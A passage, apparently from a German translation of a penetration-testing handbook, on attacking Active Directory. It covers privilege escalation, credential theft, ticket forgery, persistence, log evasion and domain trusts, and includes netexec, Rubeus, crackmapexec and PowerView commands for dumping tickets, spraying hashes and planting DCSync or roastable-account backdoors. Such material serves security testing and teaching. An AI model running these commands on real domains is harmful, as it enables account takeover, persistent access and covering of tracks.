- Du kannst auch folgende automatisierte Tools ausprobieren:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Alle Domänenbenutzer extrahieren**

  Unter Windows lassen sich ganz einfach alle Domänenbenutzernamen abrufen (`net user /domain` ,`Get-DomainUser` oder `wmic useraccount get name,sid`). Unter Linux kannst du Folgendes verwenden: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` oder `enum4linux -a -u "user" -p "password" <DC IP>`

> Auch wenn dieser Abschnitt zur Aufzählung klein wirkt, ist er der wichtigste von allen. Rufe die Links auf (vor allem die zu cmd, PowerShell, PowerView und BloodHound), lerne, wie man eine Domäne aufzählt, und übe, bis du dich sicher fühlst. Bei einem Assessment ist dies der entscheidende Moment, um einen Weg zu DA zu finden oder zu entscheiden, dass nichts erreicht werden kann.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Vorhersehbare, vorab erstellte Computerkonten -> Zugriff auf gMSA-Passwörter

Computerkonten, die für ältere Domänenbeitritte vorbereitet wurden, können ein vorhersehbares initiales Passwort behalten. Das Modul `pre2k` von NetExec identifiziert den charakteristischen `userAccountControl`-Wert `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) und versucht, mit den ersten 14 Zeichen des kleingeschriebenen Computernamens, ohne das abschließende `$`, ein Kerberos-TGT abzurufen. Betrachte diesen UAC-Wert als Filter zur Auswahl möglicher Kandidaten, statt anzunehmen, dass die Mitgliedschaft in **Pre-Windows 2000 Compatible Access** allein ein schwaches Passwort beweist.<sup>[[18]](#references)[[20]](#references)</sup>

Verwende eine authentifizierte LDAP-Aufzählung, um die Kandidaten zu testen und erfolgreiche TGTs zu speichern. `ALL=True` erweitert die Tests auf Objekte, die nicht dem Standardfilter `4128` entsprechen.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Eine fehlgeschlagene Standard-/NTLM-Bindung widerlegt diesen Befund **nicht** : Teste mit `-k`, einem FQDN, der zur DC-Adresse aufgelöst wird, und einer mit dem KDC synchronisierten Uhr. Erfolgreiche Modulausführungen speichern Kandidatenlisten und erhaltene ccaches unter `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Nachdem du die Kontrolle über den Computerprinzipal erlangt hast, untersuche seine verschachtelten Gruppenmitgliedschaften und ausgehenden Berechtigungen. Insbesondere können die im Sicherheitsdeskriptor `msDS-GroupMSAMembership` einer gMSA aufgeführten Prinzipale `msDS-ManagedPassword` auslesen; Die Ausgabe von NetExecs `--gmsa` zeigt die berechtigten Prinzipale an und gibt den aktuellen NT-Hash zurück, wenn der authentifizierende Computer dazu berechtigt ist.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Bewerte die wiederhergestellte gMSA anschließend wie alle anderen Zugangsdaten: Untersuche lokale und Domänengruppenmitgliedschaften, Anmelderechte, SPNs, Delegierung und erreichbare Dienste, bevor du Pass-the-Hash ausprobierst. Dieser ACL-basierte Abrufweg unterscheidet sich von [Golden gMSA/dMSA](golden-dmsa-gmsa.md), bei dem verwaltete Passwörter nach einer Kompromittierung des KDS-Stammschlüssels abgeleitet werden.<sup>[[20]](#references)</sup>

Ein Computerprinzipal kann auch ausgehende Kontrolle über andere Computerobjekte oder Gruppen haben. Untersuche nach dem Erlangen eines solchen Prinzips dessen verschachtelte Mitgliedschaften und effektive ACLs separat: Ein Schreibrecht für ein anderes Computerobjekt kann eine Kontoänderung ermöglichen, und Gruppenmitgliedschaftsrechte können zu einer Anmelderolle führen. Ein Flag für ein gestuftes Konto, eine vorhersehbare Namenskonvention oder eine `GenericWrite`-Kante allein belegt nicht den vollständigen Angriffspfad.

Eine lesbare Kopie eines `msDS-ManagedPassword`-Blobs in einer Datei, einer Freigabe oder einem Backup stellt einen separaten Offenlegungspfad dar: Die LDAP-Lese-ACL schützt keine Kopie, die an anderer Stelle gespeichert ist. Vergewissere dich, dass es sich um ein Managed-Password-Blob handelt, bevor du es interpretierst, und unterscheide dies sowohl von einem autorisierten LDAP-Lesezugriff als auch von der Ableitung eines KDS-Stammschlüssels.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Beim Kerberoasting werden **TGS-Tickets** abgerufen, die von Diensten verwendet werden, die an Benutzerkonten gebunden sind, und deren Verschlüsselung, die auf Benutzerpasswörtern basiert, **offline** geknackt.

Mehr dazu:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Remote-Verbindung (RDP, SSH, FTP, Win-RM usw.)

Sobald du einige Zugangsdaten hast, kannst du prüfen, ob du Zugriff auf einen **Rechner** hast. Dazu kannst du **CrackMapExec** verwenden, um mit verschiedenen Protokollen Verbindungen zu mehreren Servern herzustellen, entsprechend deinen Port-Scans.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Lokale Rechteausweitung

Wenn du kompromittierte Zugangsdaten oder eine Sitzung als regulärer Domänenbenutzer hast und auf **einen beliebigen Rechner in der Domäne** zugreifen kannst, suche nach einem Weg, **lokal deine Berechtigungen zu erweitern und Zugangsdaten zu sammeln**. Lokale Administratorrechte können es dir ermöglichen, **die Hashes anderer Benutzer** aus dem Arbeitsspeicher (LSASS) und dem lokalen Speicher (SAM) auszulesen.

In diesem Buch gibt es eine vollständige Seite zur [**lokalen Rechteausweitung unter Windows**](../windows-local-privilege-escalation/index.html) sowie eine [**Checkliste**](../checklist-windows-privilege-escalation.md). Vergiss außerdem nicht, [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) zu verwenden.

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tickets der aktuellen Sitzung

Es ist sehr **unwahrscheinlich** , dass du im aktuellen Benutzerkonto **Tickets** findest, die dir **Zugriff auf** unerwartete Ressourcen ermöglichen. Prüfen kannst du es aber:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### NTLM-Relay

Mit Domänenzugangsdaten oder einer Benutzersitzung solltest du NTLM-[**Relay-Angriffe**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) erneut in Betracht ziehen: Authentifizierte Enumeration und Techniken zur Erzwingung von Authentifizierungen können Relay-Pfade offenlegen, die während der nicht authentifizierten Aufklärung nicht verfügbar waren.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Nach Zugangsdaten in Computerfreigaben suchen | SMB-Freigaben

Nachdem du nun einige grundlegende Zugangsdaten hast, solltest du prüfen, ob du **interessante Dateien finden** kannst, die innerhalb von AD **freigegeben sind**. Du könntest das manuell erledigen, aber es ist eine sehr langweilige, sich wiederholende Aufgabe (vor allem, wenn du Hunderte von Dokumenten findest, die du überprüfen musst).

[**Folge diesem Link, um mehr über geeignete Tools zu erfahren.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>NTLM-Zugangsdaten abgreifen

Wenn du **auf andere PCs oder Freigaben zugreifen** kannst, könntest du **Dateien ablegen** (z. B. eine SCF-Datei), die bei einem Zugriff auf irgendeine Weise eine **NTLM-Authentifizierung bei dir auslösen** , sodass du die **NTLM-Challenge** **abgreifen** und knacken kannst:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Druck-Albtraum

Diese Schwachstelle ermöglichte es jedem authentifizierten Benutzer, **den Domänencontroller zu kompromittieren**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Rechteausweitung in Active Directory MIT privilegierten Anmeldedaten/Sitzung

**Für die folgenden Techniken reicht ein regulärer Domänenbenutzer nicht aus; für diese Angriffe benötigen Sie bestimmte Berechtigungen/Anmeldedaten.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Hash-Extraktion

Hoffentlich ist es Ihnen gelungen, mithilfe von **einigen kompromittierten lokalen Administratorkonten** [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md) und [Kerberoast](kerberoast.md) [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) einschließlich Relay-Angriffen sowie [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md) zu verwenden und lokal [Berechtigungen zu erweitern](../windows-local-privilege-escalation/index.html).\
Dann ist es an der Zeit, alle Hashes im Arbeitsspeicher und lokal auszulesen.\
[**Lesen Sie auf dieser Seite mehr über verschiedene Methoden, an die Hashes zu gelangen.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Hash-Weitergabe

**Sobald Sie den Hash eines Benutzers haben**, können Sie ihn verwenden, um sich als dieser **auszugeben** .\
Sie benötigen ein **Tool** , das die **NTLM-Authentifizierung mit** diesem **Hash** **durchführt**; **oder** Sie können eine neue **sessionlogon** erstellen und den **Hash** in **LSASS** **injizieren**, sodass bei jeder **durchgeführten NTLM-Authentifizierung** dieser **Hash verwendet wird.** Die zweite Option ist die Methode, die Mimikatz verwendet.\
[**Weitere Informationen finden Sie auf dieser Seite.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass-the-Hash/Pass-the-Key

Bei diesem Angriff wird **der NTLM-Hash eines Benutzers verwendet, um Kerberos-Tickets anzufordern** – als Alternative zum gängigen Pass-the-Hash-Angriff über das NTLM-Protokoll. Dies kann daher besonders **in Netzwerken nützlich sein, in denen das NTLM-Protokoll deaktiviert ist** und als Authentifizierungsprotokoll nur **Kerberos zugelassen ist** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Ticket weitergeben

Bei der Angriffsmethode **Pass The Ticket (PTT)** stehlen Angreifer **das Authentifizierungsticket eines Benutzers** statt dessen Passwort oder Hashwerten. Mit diesem gestohlenen Ticket können sie sich dann **als der Benutzer ausgeben** und sich unbefugten Zugriff auf Ressourcen und Dienste innerhalb eines Netzwerks verschaffen.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Wiederverwendung von Anmeldedaten

Wenn Sie den **Hash** oder das **Passwort** eines **lokalen Administrators** haben, sollten Sie versuchen, sich damit **lokal** bei anderen **PCs** anzumelden.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Beachten Sie, dass dies ziemlich **auffällig** ist und durch **LAPS** **eingedämmt** werden kann.

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Missbrauch von MSSQL und vertrauenswürdige Verknüpfungen

Wenn ein Benutzer über Berechtigungen für den **Zugriff auf MSSQL-Instanzen** verfügt, kann er diese möglicherweise verwenden, um **Befehle** auf dem MSSQL-Host auszuführen (wenn dieser als SA ausgeführt wird), den NetNTLM-**Hash** zu **stehlen** oder sogar einen **Relay-** **Angriff** durchzuführen.\
Wenn eine MSSQL-Instanz über eine Datenbankverknüpfung von einer anderen Instanz als vertrauenswürdig eingestuft wird, kann ein Benutzer mit Berechtigungen für die verknüpfte Datenbank möglicherweise **die Vertrauensbeziehung nutzen, um Abfragen auf der anderen Instanz auszuführen**. Diese Vertrauensstellungen können verkettet werden und schließlich zu einer falsch konfigurierten Datenbank führen, in der der Benutzer Befehle ausführen kann.\
**Die Verbindungen zwischen Datenbanken funktionieren auch über Forest-Vertrauensstellungen hinweg.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Missbrauch von IT-Asset- und Deployment-Plattformen

Inventarisierungs- und Deployment-Suiten von Drittanbietern bieten häufig leistungsstarke Möglichkeiten, an Zugangsdaten zu gelangen und Code auszuführen. Siehe:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Uneingeschränkte Delegierung

Wenn Sie ein Computerobjekt mit dem Attribut [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) finden und über Domänenberechtigungen auf dem Computer verfügen, können Sie die TGTs aller Benutzer aus dem Arbeitsspeicher auslesen, die sich auf dem Computer anmelden.\
Wenn sich also ein **Domänenadministrator am Computer anmeldet**, können Sie dessen TGT auslesen und ihn mithilfe von [Pass the Ticket](pass-the-ticket.md) imitieren.\
Dank eingeschränkter Delegierung können Sie sogar **automatisch einen Druckserver kompromittieren** (hoffentlich handelt es sich um einen Domänencontroller).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Eingeschränkte Delegierung

Wenn einem Benutzer oder Computer „eingeschränkte Delegierung“ gestattet ist, kann er **jeden beliebigen Benutzer imitieren, um auf bestimmte Dienste auf einem Computer zuzugreifen**.\
Wenn Sie dann den **Hash dieses Benutzers/Computers kompromittieren** , können Sie **jeden beliebigen Benutzer** (auch Domänenadministratoren) imitieren, um auf bestimmte Dienste zuzugreifen.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Ressourcenbasierte eingeschränkte Delegierung

Die Berechtigung **SCHREIBEN** für ein Active-Directory-Objekt auf einem Remotecomputer ermöglicht die Ausführung von Code mit **erweiterten Berechtigungen**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Missbrauch von Berechtigungen/ACLs

Der kompromittierte Benutzer könnte über **interessante Berechtigungen für bestimmte Domänenobjekte** verfügen, mit denen Sie sich später lateral **weiterbewegen** und/oder Ihre Berechtigungen **erhöhen** können.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Missbrauch des Druckwarteschlangendienstes

Ein **lauschender Spooler-Dienst** innerhalb der Domäne kann **missbraucht** werden, um **neue Zugangsdaten zu erlangen** und **Berechtigungen zu erhöhen**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Missbrauch von Sitzungen anderer Benutzer

Wenn **andere Benutzer** auf den **kompromittierten** Computer **zugreifen** , können Sie **Zugangsdaten aus dem Arbeitsspeicher auslesen** und sogar **Beacons in ihre Prozesse einschleusen** , um sie zu imitieren.\
Normalerweise greifen Benutzer über RDP auf das System zu. Hier erfahren Sie daher, wie Sie einige Angriffe auf RDP-Sitzungen anderer Benutzer durchführen:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** bietet ein System zur Verwaltung des **lokalen Administratorkennworts** auf domänenverbundenen Computern und stellt sicher, dass es **zufällig generiert**, eindeutig und regelmäßig **geändert** wird. Diese Kennwörter werden in Active Directory gespeichert. Der Zugriff darauf wird mithilfe von ACLs auf autorisierte Benutzer beschränkt. Mit ausreichenden Berechtigungen für den Zugriff auf diese Passwörter ist es möglich, sich Zugang zu anderen Computern zu verschaffen.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Zertifikatsdiebstahl

Informationen zu AD-CS-Registrierung, Zertifikatszuordnung und Enumeration vor dem Versuch, Zertifikate zu stehlen oder Vorlagen auszunutzen, finden Sie in der [Übersicht zu AD-Zertifikaten](ad-certificates.md).

Das **Zusammentragen von Zertifikaten** auf dem kompromittierten Rechner könnte eine Möglichkeit sein, die Berechtigungen innerhalb der Umgebung zu erweitern:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Missbrauch von Zertifikatvorlagen

Wenn **verwundbare Vorlagen** konfiguriert sind, ist es möglich, sie auszunutzen, um Berechtigungen zu erweitern:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Post-Exploitation mit einem Konto mit hohen Berechtigungen

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Domänenanmeldedaten auslesen

Sobald Sie über **Domänenadministrator** - oder, noch besser, **Unternehmensadministrator** -Berechtigungen verfügen, können Sie die **Domänendatenbank** **auslesen**: _ntds.dit_.

[**Weitere Informationen zum DCSync-Angriff finden Sie hier**](dcsync.md).

[**Weitere Informationen zum Stehlen der NTDS.dit-Datei finden Sie hier**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Ein lesbares Sicherungsarchiv, das `ntds.dit` zusammen mit der `SYSTEM`-Hive enthält, sollte als offengelegtes Domänenmaterial behandelt werden, noch bevor es extrahiert wird. Ein veralteter Passwort-Hash macht andere Objektattribute nicht sicher: Felder wie `description` können Anmeldedaten oder betriebliche Hinweise enthalten. Prüfen Sie zuerst die Namen der Archiveinträge und geben Sie extrahierte Datenbankinhalte nicht in der regulären Enumeration aus.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Privilege Escalation als Persistenz

Einige der zuvor besprochenen Techniken können zur Persistenz eingesetzt werden.\
Zum Beispiel könnten Sie:

- Benutzer anfällig für [**Kerberoasting**](kerberoast.md) machen

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Benutzer anfällig für [**AS-REP-Roasting**](asreproast.md) machen

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Einem Benutzer [**DCSync**](#dcsync)-Berechtigungen erteilen

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Silbernes Ticket

Beim **Silver-Ticket-Angriff** wird mithilfe des **NTLM-Hashes** (beispielsweise des **Hashes des Computerkontos**) ein **gültiges Ticket Granting Service (TGS)-Ticket** für einen bestimmten Dienst erstellt. Mit dieser Methode wird versucht, **auf die Dienstberechtigungen zuzugreifen**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Goldenes Ticket

Bei einem **Golden-Ticket-Angriff** verschafft sich ein Angreifer Zugriff auf den **NTLM-Hash des krbtgt-Kontos** in einer Active-Directory-Umgebung (AD). Dieses Konto ist besonders, da es zum Signieren aller **Ticket Granting Tickets (TGTs)** verwendet wird, die für die Authentifizierung im AD-Netzwerk unerlässlich sind.

Sobald der Angreifer diesen Hash erlangt hat, kann er **TGTs** für beliebige Konten seiner Wahl erstellen (Silver-Ticket-Angriff).


{{#ref}}
golden-ticket.md
{{#endref}}

### Diamond-Ticket

Diese ähneln Golden Tickets, sind jedoch so gefälscht, dass sie **gängige Erkennungsmechanismen für Golden Tickets umgehen.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistenz über Zertifikate eines Kontos**

**Besitz von Zertifikaten eines Kontos oder die Möglichkeit, diese anzufordern,** ist eine sehr gute Möglichkeit, dauerhaften Zugriff auf das Benutzerkonto zu behalten (selbst wenn der Benutzer sein Passwort ändert):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistenz über Zertifikate in der Domäne**

**Auch Zertifikate können genutzt werden, um sich mit hohen Berechtigungen innerhalb der Domäne dauerhaft Zugriff zu sichern:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder-Gruppe

Das **AdminSDHolder** -Objekt in Active Directory gewährleistet die Sicherheit **privilegierter Gruppen** (wie Domänen-Admins und Enterprise-Admins), indem es eine standardisierte **Access Control List (ACL)** auf diese Gruppen anwendet, um unbefugte Änderungen zu verhindern. Diese Funktion kann jedoch ausgenutzt werden: Ändert ein Angreifer die ACL von AdminSDHolder so, dass ein gewöhnlicher Benutzer Vollzugriff erhält, erlangt dieser Benutzer umfassende Kontrolle über alle privilegierten Gruppen. Diese eigentlich zum Schutz gedachte Sicherheitsmaßnahme kann sich somit ins Gegenteil verkehren und unberechtigten Zugriff ermöglichen, wenn sie nicht genau überwacht wird.

[**Weitere Informationen zur AdminDSHolder-Gruppe finden Sie hier.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM-Anmeldedaten

Auf jedem **Domänencontroller (DC)** gibt es ein **lokales Administratorkonto** . Mit Administratorrechten auf einem solchen Computer lässt sich der Hash des lokalen Administratorkontos mit **mimikatz** auslesen. Anschließend muss die Registrierung geändert werden, um **die Verwendung dieses Passworts zu aktivieren** und so den Fernzugriff auf das lokale Administratorkonto zu ermöglichen.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistenz über ACLs

Sie könnten einem **Benutzer** für bestimmte Domänenobjekte einige **besondere Berechtigungen** **erteilen** , die es dem Benutzer ermöglichen, künftig **seine Berechtigungen auszuweiten**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Sicherheitsdeskriptoren

Die **Sicherheitsdeskriptoren** dienen dazu, die **Berechtigungen** zu **speichern** , die ein **Objekt** gegenüber einem **Objekt** **hat** . Wenn Sie am **Sicherheitsdeskriptor** eines Objekts nur eine **kleine Änderung** **vornehmen** , können Sie sehr interessante Berechtigungen für dieses Objekt erlangen, ohne Mitglied einer privilegierten Gruppe sein zu müssen.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Dynamische Objekte: Anti-Forensik / Umgehung

Missbrauchen Sie die Hilfsklasse `dynamicObject`, um kurzlebige Principals/GPOs/DNS-Einträge mit `entryTTL`/`msDS-Entry-Time-To-Die` zu erstellen; sie löschen sich selbst ohne Tombstones und beseitigen LDAP-Spuren, lassen jedoch verwaiste SIDs zurück, defekte `gPLink`-Verweise oder zwischengespeicherte DNS-Antworten (z. B. eine Verunreinigung der AdminSDHolder-ACE oder schädliche `gPCFileSysPath`-/AD-integrierte DNS-Weiterleitungen).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### Skeleton Key

Manipuliere **LSASS** im Arbeitsspeicher, um ein **universelles Passwort** einzurichten, das Zugriff auf alle Domänenkonten gewährt.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Benutzerdefinierter SSP

[Erfahre hier, was ein SSP (Security Support Provider) ist.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Du kannst deinen **eigenen SSP** erstellen, um die zum Zugriff auf den Computer verwendeten **Anmeldedaten** im **Klartext** **abzufangen** .


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Es registriert einen **neuen Domänencontroller** in AD und verwendet ihn, um **Attribute zu übertragen** (SIDHistory, SPNs usw.) auf festgelegten Objekten, **ohne** **Protokolle** zu den **Änderungen** zu hinterlassen. Du benötigst **DA-Berechtigungen** und musst dich in der **Stammdomäne** befinden.\
Beachte: Wenn du falsche Daten verwendest, werden ziemlich unschöne Protokolleinträge erzeugt.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS-Persistenz

Zuvor haben wir besprochen, wie du deine Berechtigungen erweitern kannst, wenn du **über ausreichende Berechtigungen zum Lesen von LAPS-Passwörtern verfügst**. Diese Passwörter können jedoch auch dazu verwendet werden, **dauerhaften Zugriff aufrechtzuerhalten**.\
Siehe:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Berechtigungsausweitung im Forest – Domänenvertrauensstellungen

Microsoft betrachtet den **Forest** als Sicherheitsgrenze. Das bedeutet, dass **die Kompromittierung einer einzelnen Domäne potenziell zur Kompromittierung des gesamten Forests führen kann**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Eine [**Domänenvertrauensstellung**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) ist ein Sicherheitsmechanismus, der einem Benutzer aus einer **Domäne** den Zugriff auf Ressourcen in einer anderen **Domäne** ermöglicht. Sie stellt im Wesentlichen eine Verbindung zwischen den Authentifizierungssystemen der beiden Domänen her und ermöglicht so einen nahtlosen Austausch von Authentifizierungsprüfungen. Wenn Domänen eine Vertrauensstellung einrichten, tauschen sie bestimmte **Schlüssel** aus und speichern diese in ihren **Domänencontrollern (DCs)**; diese sind für die Integrität der Vertrauensstellung entscheidend.

Wenn ein Benutzer in einem typischen Szenario auf einen Dienst in einer **vertrauenswürdigen Domäne** zugreifen möchte, muss er zunächst beim DC seiner eigenen Domäne ein spezielles Ticket namens **domänenübergreifendes TGT** anfordern. Dieses TGT wird mit einem gemeinsam genutzten **Schlüssel** verschlüsselt, auf den sich beide Domänen geeinigt haben. Anschließend legt der Benutzer dieses TGT dem **DC der vertrauenswürdigen Domäne** vor, um ein Dienstticket (**TGS**) zu erhalten. Nach erfolgreicher Validierung des domänenübergreifenden TGT durch den DC der vertrauenswürdigen Domäne stellt dieser ein TGS aus, das dem Benutzer Zugriff auf den Dienst gewährt.

**Schritte**:

1. Ein **Clientcomputer** in **Domäne 1** startet den Vorgang, indem er seinen **NTLM-Hash** verwendet, um bei seinem **Domänencontroller (DC1)** ein **Ticket Granting Ticket (TGT)** anzufordern.
2. DC1 stellt ein neues TGT aus, wenn der Client erfolgreich authentifiziert wurde.
3. Der Client fordert anschließend bei DC1 ein **bereichsübergreifendes TGT** an, das für den Zugriff auf Ressourcen in **Domäne 2** benötigt wird.
4. Das bereichsübergreifende TGT wird mit einem **Vertrauensschlüssel** verschlüsselt, der im Rahmen der zweiseitigen Domänenvertrauensstellung zwischen DC1 und DC2 gemeinsam genutzt wird.
5. Der Client übermittelt das bereichsübergreifende TGT an den **Domänencontroller von Domäne 2 (DC2)**.
6. DC2 überprüft das bereichsübergreifende TGT mithilfe des gemeinsam genutzten Vertrauensschlüssels und stellt, sofern es gültig ist, einen **Ticket Granting Service (TGS)** für den Server in Domäne 2 aus, auf den der Client zugreifen möchte.
7. Schließlich legt der Client dem Server dieses TGS vor, das mit dem Hash des Serverkontos verschlüsselt ist, um auf den Dienst in Domäne 2 zuzugreifen.

### <span class="translation-source-anchor" id="different-trusts"></span>Verschiedene Vertrauensstellungen

Wichtig ist, dass **eine Vertrauensstellung einseitig oder zweiseitig sein kann**. Bei einer zweiseitigen Vertrauensstellung vertrauen sich beide Domänen gegenseitig. Bei einer **einseitigen** Vertrauensstellung ist eine Domäne die **vertrauenswürdige** und die andere die **vertrauende** Domäne. Im letzteren Fall **können Sie nur von der vertrauenswürdigen Domäne aus auf Ressourcen innerhalb der vertrauenden Domäne zugreifen**.

Wenn Domäne A Domäne B vertraut, ist A die vertrauende und B die vertrauenswürdige Domäne. In **Domäne A** handelt es sich außerdem um eine **ausgehende Vertrauensstellung** und in **Domäne B** um eine **eingehende Vertrauensstellung**.

**Verschiedene Vertrauensbeziehungen**

- **Übergeordnete und untergeordnete Vertrauensstellungen**: Dies ist eine gängige Konfiguration innerhalb derselben Gesamtstruktur, bei der eine untergeordnete Domäne automatisch eine transitive, zweiseitige Vertrauensstellung zu ihrer übergeordneten Domäne besitzt. Im Wesentlichen bedeutet dies, dass Authentifizierungsanforderungen nahtlos zwischen der übergeordneten und der untergeordneten Domäne weitergeleitet werden können.
- **Quervertrauensstellungen**: Diese auch als „Verknüpfungsvertrauensstellungen“ bezeichneten Vertrauensstellungen werden zwischen untergeordneten Domänen eingerichtet, um Weiterleitungsprozesse zu beschleunigen. In komplexen Gesamtstrukturen müssen Authentifizierungsverweise in der Regel bis zur Stamm-Domäne der Gesamtstruktur und dann wieder hinunter zur Zieldomäne weitergeleitet werden. Durch das Einrichten von Querverbindungen wird dieser Weg verkürzt, was besonders in geografisch weit verteilten Umgebungen von Vorteil ist.
